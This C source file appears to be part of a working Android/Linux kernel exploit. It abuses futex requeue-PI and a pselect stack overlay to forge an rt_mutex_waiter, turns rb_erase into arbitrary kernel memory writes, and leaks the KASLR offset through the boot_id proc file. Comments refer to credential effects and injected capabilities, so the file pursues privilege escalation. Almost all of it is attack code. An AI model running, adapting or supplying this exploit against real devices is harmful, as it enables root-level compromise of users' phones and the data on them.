/* SPDX-License-Identifier: AGPL-3.0-only
 * Portions derived from GhostLock-OPPO-PCKM00 (Apache-2.0); see NOTICE. */
#include "common.h"

#define SLIDE_MAX_ATTEMPTS 20
#define SLIDE_CONSUME_DELAY 0
#define SLIDE_CONSUME_USEC 50000   /* 50ms: 确保 T1 已阻塞在 do_select */
#define SLIDE_PSELECT_NFDS PSELECT_ROUTE_NFDS
#define SLIDE_PSELECT_PAD_BYTES 0
#define SLIDE_PSELECT_WORD_SHIFT PSELECT_WAITER_WORD_SHIFT
#define SLIDE_WAIT_SECONDS 6

/* A successful chain takes microseconds; a miss stalls until the pselect
 * timeout (~20 s). Y75_CHAIN_MAX_USEC lets the caller treat a stall as a
 * failure so Y75_CHAIN_RETRY can fire a fresh lane. Default keeps the old
 * 20 s threshold. */
static long slide_max_usec(void) {
  const char *v = getenv("Y75_CHAIN_MAX_USEC");
  if (!v || !v[0]) return 20000000;
  long n = atol(v);
  if (n < 1000) n = 1000;
  if (n > 60000000) n = 60000000;
  return n;
}
int slide_write_active = 0;
int slide_write_reverse = 0;  /* reverse rb shape: pc=value, right=target */
int slide_route_delay_usec = PSELECT_ENTER_DELAY_USEC;
int slide_write_done = 0;
static int slide_write_ok = 0;
uintptr_t slide_write_target = 0;
uintptr_t slide_write_value = 0;
uintptr_t slide_write_task = 0;

static uint32_t slide_f_wait;
static uint32_t slide_f_pi_target;
static uint32_t slide_f_pi_chain;
static atomic_int slide_waiter_ready;
static atomic_int slide_waiter_waiting;
static atomic_int slide_owner_started;
static atomic_int slide_route_done;
static atomic_int slide_requeue_ok;
static atomic_int slide_waiter_tid;
static atomic_int slide_consume_calls;
static atomic_int slide_consume_go;
static atomic_int slide_consume_seen;
static atomic_int slide_consume_lost;
static atomic_int slide_consume_enter_sched;
static atomic_int slide_consume_stop;
static atomic_int slide_consume_sched_ok;
static atomic_int slide_consume_last_sched_ret;
static atomic_int slide_consume_last_sched_errno;

int slide_pselect_words_per_set(void) {
  int bits_per_word = (int)(8 * sizeof(unsigned long));
  return (SLIDE_PSELECT_NFDS + bits_per_word - 1) / bits_per_word;
}

int slide_pselect_global_word(int waiter_word) {
  return SLIDE_PSELECT_WORD_SHIFT + waiter_word;
}

int slide_pselect_put_global_word(
    fd_set *in, fd_set *out, fd_set *ex, int words_per_set,
    int global_word, uint64_t value) {
  if (global_word < 0) {
    return 0;
  }

  int set_idx = global_word / words_per_set;
  int word_idx = global_word % words_per_set;
  switch (set_idx) {
    case 0:
      fdset_put_word(in, word_idx, value);
      return 1;
    case 1:
      fdset_put_word(out, word_idx, value);
      return 1;
    case 2:
      fdset_put_word(ex, word_idx, value);
      return 1;
    default:
      return 0;
  }
}



void slide_pselect_put_waiter_word(
    fd_set *in, fd_set *out, fd_set *ex, int words_per_set,
    int waiter_word, uint64_t value, const char *name) {
  int global_word = slide_pselect_global_word(waiter_word);
  int placed = slide_pselect_put_global_word(
      in, out, ex, words_per_set, global_word, value);
  if (!placed) {
    pr_warning("slide pselect cannot place %s waiter_word=%d global_word=%d "
               "words_per_set=%d nfds=%d\n",
               name, waiter_word, global_word, words_per_set,
               SLIDE_PSELECT_NFDS);
  }
}

void prepare_slide_pselect_fdsets(fd_set *in, fd_set *out, fd_set *ex) {
  FD_ZERO(in);
  FD_ZERO(out);
  FD_ZERO(ex);

  int words_per_set = slide_pselect_words_per_set();
  /* 4.14 rt_mutex_waiter layout (CONFIG_DEBUG_RT_MUTEXES off):
   *   tree_entry 0x00, pi_tree_entry 0x18, task 0x30, lock 0x38,
   *   prio 0x40, deadline 0x48, size 0x50.
   * SLIDE_PSELECT_WORD_SHIFT (=PSELECT_WAITER_WORD_SHIFT=2) is applied by
   * slide_pselect_put_waiter_word: fd_set word = shift + waiter_word, i.e.
   * waiter offset = (fd_set word - 2)*8. words[] below are waiter_word
   * (offset/8) values. */
  struct slide_waiter_word {
    int word;
    uint64_t value;
    const char *name;
  };

  if (slide_write_active && slide_write_reverse) {
    /* Reverse shape: node.pc = value, node.right = target, node.left = 0.
     * rb_erase case 1 promotes the right child: *target = value, and the
     * parent store hits *(value+8) (a side effect we repair via the channel
     * or tolerate). Keeps fake fops->owner NULL. */
    struct slide_waiter_word wr[] = {
      {0, slide_write_value, "wr_pc"},
      {1, slide_write_target, "wr_right"},
      {2, 0, "wr_left"},
      {3, 0, "wr_pi_pc"},
      {4, 0, "wr_pi_right"},
      {5, 0, "wr_pi_left"},
      /* payload-mapped fake task (page = payload + SKB_DATA_DELTA); the raw
       * FAKE_TASK_OFF page slot can be occupied by ebitmap chain nodes. */
      {6, slide_write_task ? slide_write_task : page_base + FAKE_TASK_OFF + SKB_DATA_DELTA, "wr_task"},
      {7, fake_lock, "wr_lock"},
      {8, FAKE_WAITER_PRIO, "wr_prio"},
    };
    for (size_t i = 0; i < sizeof(wr) / sizeof(wr[0]); i++) {
      slide_pselect_put_waiter_word(
          in, out, ex, words_per_set, wr[i].word, wr[i].value, wr[i].name);
    }
    return;
  }
  if (slide_write_active) {
    /* 通用 8 字节写：node.pc = target-8 -> 目标 = parent->rb_right = target；
     * node.left = value -> 写入值（副作用 *(value)=pc）。 */
    struct slide_waiter_word wt[] = {
      /* Low bit 0 = RED: with a NULL promoted child, __rb_erase_color is
       * skipped (rebalance = __rb_is_black(pc) ? parent : NULL). Do NOT set
       * bit0 - that marks it BLACK and the colour walk dereferences the
       * neighbours (proven by a device oops). */
      {0, slide_write_target - 8, "wr_pc"},
      {1, 0, "wr_right"},
      {2, slide_write_value, "wr_left"},
      {3, 0, "wr_pi_pc"},
      {4, 0, "wr_pi_right"},
      {5, 0, "wr_pi_left"},
      /* payload-mapped fake task (page = payload + SKB_DATA_DELTA); the raw
       * FAKE_TASK_OFF page slot can be occupied by ebitmap chain nodes. */
      {6, slide_write_task ? slide_write_task : page_base + FAKE_TASK_OFF + SKB_DATA_DELTA, "wr_task"},
      {7, fake_lock, "wr_lock"},
      {8, FAKE_WAITER_PRIO, "wr_prio"},
    };
    for (size_t i = 0; i < sizeof(wt) / sizeof(wt[0]); i++) {
      slide_pselect_put_waiter_word(
          in, out, ex, words_per_set, wt[i].word, wt[i].value, wt[i].name);
    }
    return;
  }

  struct slide_waiter_word words[] = {
    /* PD2156 泄露写形状（tree_entry 单边 erase）：
     * node.pc = entry(0x24fa320) -> parent=entry，目标 = parent->rb_right = entry+8 = boot_id.data；
     * node.left = entry+0x18        -> 写入值 V，其 +8 处为 proc_handler=&proc_do_uuid(slid)；
     * 附带副作用 *(V)=pc（覆写 entry.child，无害）。读取 boot_id 取 raw[8..15]。
     * task 用 spray 页内 fake_task（state=0，wake_up_process 走 early-return，安全）。 */
    {0, SLIDE_LOGGERS_0_1, "tree_pc"},
    {1, 0, "tree_right"},
    {2, SLIDE_RANDOM_BOOT_ID_DATA, "tree_left"},
    {3, 0, "pi_tree_pc"},
    {4, 0, "pi_tree_right"},
    {5, 0, "pi_tree_left"},
    {6, page_base + FAKE_TASK_OFF, "task"},
    {7, fake_lock, "lock"},
    {8, FAKE_WAITER_PRIO, "prio"},
  };
  for (size_t i = 0; i < sizeof(words) / sizeof(words[0]); i++) {
    struct slide_waiter_word *w = &words[i];
    slide_pselect_put_waiter_word(
        in, out, ex, words_per_set, w->word, w->value, w->name);
  }
}

void open_slide_selected_fds(fd_set *in, fd_set *out, fd_set *ex, int read_fd) {
  for (int fd = 0; fd < SLIDE_PSELECT_NFDS; fd++) {
    if (FD_ISSET(fd, in) || FD_ISSET(fd, out) || FD_ISSET(fd, ex)) {
      dup2(read_fd, fd);
    }
  }
  dup2(read_fd, SLIDE_PSELECT_NFDS - 1);
  FD_SET(SLIDE_PSELECT_NFDS - 1, ex);
}

void slide_pselect_stack_copy(void) {
  if (!page_base || !fake_lock || !fake_w0) {
    pr_error("slide pselect missing kernel page base=%016zx lock=%016zx w0=%016zx\n",
             page_base, fake_lock, fake_w0);
    return;
  }

  int pipefd[2] = {-1, -1};
  SYSCHK(pipe(pipefd));
  int block_fd = (int)syscall(SYS_timerfd_create, CLOCK_MONOTONIC, 0);
  if (block_fd < 0) {
    pr_warning("slide timerfd_create failed errno=%d; using pipe read end\n",
               errno);
    block_fd = pipefd[0];
  }
  int high_read = fcntl(block_fd, F_DUPFD, SLIDE_PSELECT_NFDS + 16);
  if (high_read < 0) {
    pr_error("slide pselect F_DUPFD read errno=%d\n", errno);
    if (block_fd != pipefd[0]) {
      close(block_fd);
    }
    close(pipefd[0]);
    close(pipefd[1]);
    return;
  }

  fd_set in;
  fd_set out;
  fd_set ex;
  /* open_slide_selected_fds() dup2()s over every fd set in the crafted
   * bitmaps, which can include 0/1/2. Save them so logging and stdin survive. */
  int saved_fd[3];
  for (int i = 0; i < 3; i++) saved_fd[i] = fcntl(i, F_DUPFD, 64);
  prepare_slide_pselect_fdsets(&in, &out, &ex);
  open_slide_selected_fds(&in, &out, &ex, high_read);

  atomic_store(&slide_consume_stop, 0);
  atomic_store(&slide_consume_go, 0);
  atomic_store(&slide_consume_seen, 0);
  atomic_store(&slide_consume_lost, 0);
  atomic_store(&slide_consume_enter_sched, 0);
  atomic_store(&slide_consume_calls, 0);
  atomic_store(&slide_consume_sched_ok, 0);
  atomic_store(&slide_consume_last_sched_ret, -1);
  atomic_store(&slide_consume_last_sched_errno, 0);

  struct timespec timeout = {
    .tv_sec = PSELECT_TIMEOUT_SEC,
    .tv_nsec = 0,
  };
  struct timespec *timeoutp = &timeout;

  atomic_store(&slide_consume_go, 1);
  errno = 0;

  int ret = pselect(SLIDE_PSELECT_NFDS, &in, &out, &ex, timeoutp, NULL);
  int saved_errno = errno;
  for (int i = 0; i < 3; i++) {
    if (saved_fd[i] >= 0) { dup2(saved_fd[i], i); close(saved_fd[i]); }
  }
  atomic_store(&slide_consume_go, 0);
  pr_info("slide pselect returned ret=%d errno=%d calls=%d sched_ok=%d "
          "last_sched_ret=%d last_sched_errno=%d\n",
          ret, saved_errno, atomic_load(&slide_consume_calls),
          atomic_load(&slide_consume_sched_ok),
          atomic_load(&slide_consume_last_sched_ret),
          atomic_load(&slide_consume_last_sched_errno));

  close(high_read);
  if (block_fd != pipefd[0]) {
    close(block_fd);
  }
  close(pipefd[0]);
  close(pipefd[1]);
}

/* Keep signals from interrupting the pselect overlay (EINTR would unwind the
 * waiter's stack frame before the PI walk reads it). */
static void slide_block_signals(void) {
  sigset_t all;
  sigfillset(&all);
  sigprocmask(SIG_BLOCK, &all, NULL);
}

/* With CAP_SYS_NICE (injected earlier in the same process) keep this thread in
 * an RT class so a CFS tick cannot clobber the pselect payload. */
static void slide_try_rt(void) {
  struct sched_param sp;
  memset(&sp, 0, sizeof(sp));
  sp.sched_priority = 99;
  errno = 0;
  int r = sched_setscheduler(0, SCHED_FIFO, &sp);
  pr_info("slide rt: ret=%d errno=%d\n", r, errno);
}

void *slide_consumer_thread(void *arg __attribute__((unused))) {
  slide_block_signals();
  slide_try_rt();
  disable_rseq_for_thread();
  pin_to_core(CONSUMER_CORE);

  int seen = 0;
  for (;;) {
    int seq = atomic_load(&slide_consume_go);
    if (seq == 0 || seq == seen) {
      __asm__ volatile("yield" ::: "memory");
      if (atomic_load(&slide_consume_stop)) {
        return NULL;
      }
      continue;
    }

    seen = seq;
    atomic_store(&slide_consume_seen, seen);
    if (SLIDE_CONSUME_USEC) {
      usleep(SLIDE_CONSUME_USEC);
    } else {
      for (int spin = 0; spin < SLIDE_CONSUME_DELAY; spin++) {
        __asm__ volatile("yield" ::: "memory");
      }
    }
    if (atomic_load(&slide_consume_go) != seq) {
      int lost = atomic_load(&slide_consume_lost) + 1;
      atomic_store(&slide_consume_lost, lost);
      continue;
    }

    if (seq == 1) {
      int d = slide_route_delay_usec;
      if (d > 0) usleep((useconds_t)d);
    }

    if (!atomic_load(&slide_requeue_ok)) {
      return NULL;
    }
    int tid = atomic_load(&slide_waiter_tid);
    int calls = atomic_load(&slide_consume_calls);
    int entered = atomic_load(&slide_consume_enter_sched) + 1;
    atomic_store(&slide_consume_enter_sched, entered);
    atomic_store(&slide_consume_calls, calls + 1);
    errno = 0;
    long alive_ret = syscall(SYS_tgkill, getpid(), tid, 0);
    pr_info("slide consumer tid=%d calls=%d alive_ret=%ld alive_errno=%d\n",
            tid, calls, alive_ret, errno);
    struct timespec ts0, ts1;
    clock_gettime(CLOCK_MONOTONIC, &ts0);
    errno = 0;
    long ret = sched_setattr_tid(tid, (calls % 19) + 1);
    int saved_errno = errno;
    clock_gettime(CLOCK_MONOTONIC, &ts1);
    long sched_usec = (ts1.tv_sec - ts0.tv_sec) * 1000000L +
                      (ts1.tv_nsec - ts0.tv_nsec) / 1000L;
    pr_info("slide consumer sched ret=%ld errno=%d usec=%ld\n",
            ret, saved_errno, sched_usec);
    if (ret != 0) {
      struct timespec ft = {.tv_sec = 0, .tv_nsec = 50000000};
      errno = 0;
      long fret = futex_op(&slide_f_pi_target, FUTEX_LOCK_PI, 0, &ft, NULL, 0);
      int ferrno = errno;
      pr_info("slide consumer futex_lock_pi ret=%ld errno=%d\n", fret, ferrno);
      if (fret == 0) {
        futex_op(&slide_f_pi_target, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
        ret = 0;
      }
    }
    atomic_store(&slide_consume_last_sched_ret, (int)ret);
    atomic_store(&slide_consume_last_sched_errno, saved_errno);
    if (slide_write_active) {
      y75_g7_trace("slide: consumer tid=%d ret=%ld errno=%d usec=%ld\n",
                   tid, ret, saved_errno, sched_usec);
      /* On a loaded device the consumer can be scheduled seconds late but the
       * chain still completes; the caller verifies the actual cred effect. */
      slide_write_done = (ret == 0 && sched_usec < slide_max_usec()) ? 1 : 0;
      slide_write_ok = slide_write_done;
    }
    if (ret == 0) {
      int sched_ok = atomic_load(&slide_consume_sched_ok) + 1;
      atomic_store(&slide_consume_sched_ok, sched_ok);
    }
    atomic_store(&slide_consume_stop, 1);
    while (atomic_load(&slide_consume_go)) {
      __asm__ volatile("yield" ::: "memory");
    }
    return NULL;
  }
}

void *slide_waiter_thread(void *arg __attribute__((unused))) {
  slide_block_signals();
  slide_try_rt();
  int tid = (int)SYSCHK(syscall(SYS_gettid));
  atomic_store(&slide_waiter_tid, tid);

  if (futex_op(&slide_f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0) != 0) {
    pr_error("slide waiter lock chain errno=%d\n", errno);
    return NULL;
  }

  atomic_store(&slide_waiter_ready, 1);
  while (!atomic_load(&slide_owner_started)) {
    usleep(1000);
  }

  struct timespec timeout;
  SYSCHK(clock_gettime(CLOCK_MONOTONIC, &timeout));
  timeout.tv_sec += SLIDE_WAIT_SECONDS;

  atomic_store(&slide_waiter_waiting, 1);
  pr_info("slide waiter pre-requeue-wait\n");
  errno = 0;
  int wr = futex_op(&slide_f_wait, FUTEX_WAIT_REQUEUE_PI, 0, &timeout,
           &slide_f_pi_target, 0);
  pr_info("slide waiter post-requeue-wait ret=%d errno=%d\n", wr, errno);
  futex_op(&slide_f_pi_chain, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  pr_info("slide waiter pre-pselect\n");

  slide_pselect_stack_copy();
  pr_info("slide waiter post-pselect\n");
  atomic_store(&slide_route_done, 1);

  for (;;) {
    sleep(1);
  }
}

void *slide_owner_thread(void *arg __attribute__((unused))) {
  slide_block_signals();
  slide_try_rt();
  errno = 0;
  int o1 = futex_op(&slide_f_pi_target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  pr_info("slide owner lock target ret=%d errno=%d\n", o1, errno);
  if (o1 != 0) {
    pr_error("slide owner lock target errno=%d\n", errno);
    return NULL;
  }

  while (!atomic_load(&slide_waiter_ready)) {
    usleep(1000);
  }

  atomic_store(&slide_owner_started, 1);
  futex_op(&slide_f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);

  for (;;) {
    sleep(1);
  }
}

int hex_value(char c) {
  if (c >= '0' && c <= '9') {
    return c - '0';
  }
  if (c >= 'a' && c <= 'f') {
    return c - 'a' + 10;
  }
  if (c >= 'A' && c <= 'F') {
    return c - 'A' + 10;
  }
  return -1;
}

uint64_t slide_read_stext(void) {
  char buf[64];
  unsigned char raw[16];
  int fd = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
  if (fd < 0) {
    pr_warning("slide boot_id read denied errno=%d\n", errno);
    return 0;
  }

  ssize_t n = read(fd, buf, sizeof(buf) - 1);
  int saved_errno = errno;
  close(fd);
  if (n < 0) {
    pr_warning("slide boot_id read failed errno=%d\n", saved_errno);
    return 0;
  }
  buf[n] = 0;

  int nibble = -1;
  int out = 0;
  for (ssize_t i = 0; i < n && out < 16; i++) {
    int v = hex_value(buf[i]);
    if (v < 0) {
      continue;
    }
    if (nibble < 0) {
      nibble = v;
      continue;
    }
    raw[out++] = (unsigned char)((nibble << 4) | v);
    nibble = -1;
  }
  if (out != 16) {
    pr_warning("slide short boot_id parse out=%d n=%zd\n", out, n);
    return 0;
  }

  uint64_t leaked = 0;
  /* raw[0..7] 被 rb_erase 副作用覆写为静态值；raw[8..15] = proc_do_uuid(slid) */
  for (int i = 0; i < 8; i++) {
    leaked |= (uint64_t)raw[8 + i] << (i * 8);
  }
  if ((leaked >> 48) != 0xffff) {
    pr_warning("slide bad leaked pointer=%016llx\n",
               (unsigned long long)leaked);
    return 0;
  }

  uint64_t off = SLIDE_LEAKED_IMAGE_OFF; /* &"boot_id" 静态地址偏移 */
  uint64_t stext = leaked - off;
  pr_success("slide boot_id_leaked_known_ptr pid=%d value=%016llx stext=%016llx\n",
             getpid(), (unsigned long long)leaked, (unsigned long long)stext);
  pr_success("slide boot_id-derived_stext pid=%d value=%016llx\n",
             getpid(), (unsigned long long)stext);
  return stext;
}
uint64_t slide_child_leak_stext(void) {
  pthread_t waiter;
  pthread_t owner;
  pthread_t consumer;
  SYSCHK(pthread_create(&waiter, NULL, slide_waiter_thread, NULL));
  SYSCHK(pthread_create(&owner, NULL, slide_owner_thread, NULL));
  SYSCHK(pthread_create(&consumer, NULL, slide_consumer_thread, NULL));

  while (!atomic_load(&slide_waiter_waiting) ||
         !atomic_load(&slide_owner_started)) {
    usleep(1000);
  }

  /* 等 T1 真正进入 futex 等待队列后再 requeue，否则 val=0 / 无操作 */
  usleep(30000);
  int rq = 0;
  for (int tq = 0; tq < 10; tq++) {
    errno = 0;
    rq = futex_op(&slide_f_wait, FUTEX_CMP_REQUEUE_PI, 1, (void *)1,
                  &slide_f_pi_target, 0);
    pr_info("slide cmp_requeue_pi try=%d ret=%d errno=%d\n", tq, rq, errno);
    if (rq != 0) break;
    usleep(10000);
  }
  atomic_store(&slide_requeue_ok, (rq == -1 && errno == EDEADLK) ? 1 : 0);
  pr_info("slide requeue_ok=%d (need EDEADLK)\n", atomic_load(&slide_requeue_ok));
  y75_g7_trace("slide: requeue_ok=%d rq=%d errno=%d\n",
               atomic_load(&slide_requeue_ok), rq, errno);

  while (!atomic_load(&slide_route_done)) {
    sleep(1);
  }

  if (slide_write_active) {
    usleep(300000);   /* 等 consumer 记录写链结果 */
    return slide_write_ok ? 1 : 0;
  }
  return slide_read_stext();
}

uint64_t slide_write_test_run(void) {
  return slide_child_leak_stext();
}



/* crashdiag：用未映射地址作 fake_lock 页，强制在 PI 链 walk 中触发缺页 Oops，
 * 用于验证 KASLR 跨重启确定性（Oops 会打印 Kernel Offset / PHYS_OFFSET）。 */

